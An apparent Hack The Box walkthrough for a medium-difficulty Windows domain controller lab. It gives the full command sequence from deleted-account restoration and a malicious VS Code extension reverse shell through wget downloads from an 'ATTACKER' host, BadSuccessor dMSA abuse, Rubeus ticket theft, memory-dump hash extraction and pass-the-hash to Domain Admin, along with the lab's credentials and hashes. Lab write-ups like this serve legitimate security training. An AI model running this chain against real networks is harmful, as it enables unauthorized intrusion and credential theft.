# Checkpoint - HTB Walkthrough
> **Machine:** Checkpoint **Difficulty:** Medium **OS:** Windows Server 2025 **Domain:** `checkpoint.htb` **Initial Credentials:** `alex.turner : Checkpoint2024!`

![Checkpoint overview](images/checkpoint/overview.png)

---

## Attack Path

```
alex.turner
  → Restore deleted Mark.Davies account
  → Password reuse → Mark.Davies
  → Upload malicious VSIX
  → Reverse shell as ryan.brooks
  → BadSuccessor (CVE-2025-53779)
  → Obtain svc_deploy NTLM hash
  → Access VMBackups
  → Download memory dump
  → Volatility hashdump
  → Administrator NTLM hash
  → Domain Admin
```

---

## 1. Initial Enumeration

### Nmap

```bash
nmap -sC -sV -T4 -oA checkpoint 10.129.23.206
```

**Important ports:**

|Port|Service|
|---|---|
|53|DNS|
|88|Kerberos|
|389|LDAP|
|445|SMB|
|5985|WinRM|
|636|LDAPS|
|3268|Global Catalog|

**Observations:**

- Domain Controller
- Domain: `checkpoint.htb`
- SMB signing enabled
- WinRM exposed

---

## 2. SMB Enumeration

Using the provided credentials:

```bash
netexec smb 10.129.23.206 -u alex.turner -p 'Checkpoint2024!' --shares
```

**Interesting shares:**

|Share|Access|Remark|
|---|---|---|
|DevDrop|READ|VS Code extensions share for approved .vsix packages|
|VMBackups|NO ACCESS|-|
|NETLOGON|-|-|
|SYSVOL|-|-|

---

## 3. BloodHound Enumeration

Dump data:

```bash
bloodyAD -d checkpoint.htb --host dc01.checkpoint.htb -u alex.turner -p 'Checkpoint2024!' get bloodhound
```

Import into BloodHound.

**Important findings:**

- `alex.turner` → **GenericWrite** → `Mark.Davies`
- `ryan.brooks` → **GenericWrite** → `svc_deploy`

---

## 4. Restore Mark Davies

Find writable objects:

```bash
bloodyAD --host dc01.checkpoint.htb -d checkpoint.htb -u alex.turner -p 'Checkpoint2024!' get writable
```

Deleted object discovered:

```
CN=Mark Davies\0ADEL:...
```

Restore it:

```bash
bloodyAD -d checkpoint.htb --host dc01.checkpoint.htb -u alex.turner -p 'Checkpoint2024!' set restore 'CN=Mark Davies\0ADEL:GUID,CN=Deleted Objects,DC=checkpoint,DC=htb'
```

**Success** — Restored under: `CN=Mark Davies,OU=Employees,...`

---

## 5. Password Reuse

Test credentials:

```bash
netexec smb 10.129.23.206 -u Mark.Davies -p 'Checkpoint2024!'
```

✅ Success.

---

## 6. DevDrop Write Access

Enumerate shares again:

```bash
netexec smb 10.129.23.206 -u Mark.Davies -p 'Checkpoint2024!' --shares
```

Now: `DevDrop` → **READ, WRITE**

---

## 7. Malicious VSIX

Create VS Code extension.

Upload:

```bash
smbclient //10.129.23.206/DevDrop -U 'checkpoint.htb/Mark.Davies%Checkpoint2024!'
```

```
put evil.vsix
```

---

## 8. Reverse Shell

Listener:

```bash
rlwrap nc -lvnp 4444
```

Eventually:

```
PS C:\Program Files\Microsoft VS Code>
```

**User:** `ryan.brooks`

---

## 9. Upload Tools

Host:

```bash
python3 -m http.server 8080
```

Download:

```powershell
wget http://ATTACKER/Get-BadSuccessorOUPermissions.ps1 -OutFile Get-BadSuccessorOUPermissions.ps1
wget http://ATTACKER/SharpSuccessor.exe -OutFile SharpSuccessor.exe
wget http://ATTACKER/Rubeus.exe -OutFile Rubeus.exe
```

---

## 10. Verify Vulnerable OU

From Kali:

```bash
netexec ldap 10.129.23.206 -u Mark.Davies -p 'Checkpoint2024!' -M badsuccessor
```

**Output:**

```
alex.turner  → OU=Employees
ryan.brooks  → OU=DMSAHolder
```

---

## 11. SharpSuccessor

Create malicious dMSA:

```powershell
.\SharpSuccessor.exe add `
  /impersonate:Administrator `
  /path:"OU=DMSAHolder,DC=checkpoint,DC=htb" `
  /account:ryan.brooks `
  /name:evildmsa
```

**Output:**

```
Created dMSA object
Successfully weaponized dMSA object
```

---

## 12. Extract Ryan TGT

Rubeus:

```powershell
.\Rubeus.exe tgtdeleg /nowrap
```

Copy: `base64(ticket.kirbi)`

---

## 13. Convert Ticket

Decode:

```bash
cat ryan.b64 | base64 -d > ryan.kirbi
```

Convert:

```bash
impacket-ticketConverter ryan.kirbi ryan.ccache
```

Export:

```bash
export KRB5CCNAME=ryan.ccache
```

---

## 14. Execute BadSuccessor

```bash
bloodyAD --host dc01.checkpoint.htb -d checkpoint.htb -u ryan.brooks -k ccache=ryan.ccache add badSuccessor evil-dmsa \
  -t 'CN=SVC_DEPLOY,OU=SERVICEACCOUNTS,DC=CHECKPOINT,DC=HTB' \
  --ou 'OU=DMSAHolder,DC=checkpoint,DC=htb'
```

**Recovered:**

```
dMSA previous keys found in TGS:
RC4: e16081eb077aca74bdbf8af12af43ac9
```

**svc_deploy hash:** `e16081eb077aca74bdbf8af12af43ac9`

---

## 15. Authenticate as svc_deploy

Verify:

```bash
netexec smb 10.129.23.206 -u svc_deploy -H e16081eb077aca74bdbf8af12af43ac9
```

**Success:** `checkpoint.htb\svc_deploy`

---

## 16. Access VMBackups

Connect:

```bash
smbclient //10.129.23.206/VMBackups -U 'checkpoint.htb/svc_deploy%e16081eb077aca74bdbf8af12af43ac9' --pw-nt-hash
```

Navigate:

```
cd "NightlyBackup_2024-11-01/memory forensics"
ls
```

**Interesting file:** `Windows Server 2019-Snapshot1.vmem`

---

## 17. Download Memory Dump

```bash
mkdir loot
smbclient //10.129.23.206/VMBackups -U 'checkpoint.htb/svc_deploy%e16081eb077aca74bdbf8af12af43ac9' --pw-nt-hash \
  -c 'lcd loot;cd "NightlyBackup_2024-11-01/memory forensics";get "Windows Server 2019-Snapshot1.vmem"'
```

---

## 18. Volatility

Setup:

```bash
python3 -m venv .venv-vol
source .venv-vol/bin/activate
pip install volatility3 pycryptodomex
```

Profile:

```bash
vol -f "Windows Server 2019-Snapshot1.vmem" windows.info.Info
```

---

## 19. Hashdump

```bash
vol -f "Windows Server 2019-Snapshot1.vmem" windows.hashdump.Hashdump
```

**Recovered:**

```
Administrator:f29e9c014295b9b32139b09a2790be3b
```

---

## 20. Domain Administrator

Pass-the-Hash:

```bash
netexec smb 10.129.23.206 -u administrator -H f29e9c014295b9b32139b09a2790be3b
```

Or:

```bash
evil-winrm -i 10.129.23.206 -u administrator -H f29e9c014295b9b32139b09a2790be3b
```

---

## Flags

|Flag|Obtained As|
|---|---|
|User|`ryan.brooks`|
|Root|`Administrator`|

---

## Key Techniques Learned

- BloodHound ACL analysis
- AD deleted object restoration
- Password reuse
- VSIX supply-chain attacks
- Reverse shells through VS Code
- BadSuccessor (CVE-2025-53779)
- Rubeus `tgtdeleg`
- Kerberos ticket conversion
- dMSA abuse
- Pass-the-Hash
- SMB backup abuse
- Memory forensics with Volatility
- SAM hash extraction

---

## Final Credentials / Hashes

|Account|Credential|
|---|---|
|alex.turner|`Checkpoint2024!`|
|Mark.Davies|`Checkpoint2024!`|
|svc_deploy|`e16081eb077aca74bdbf8af12af43ac9`|
|Administrator|`f29e9c014295b9b32139b09a2790be3b`|
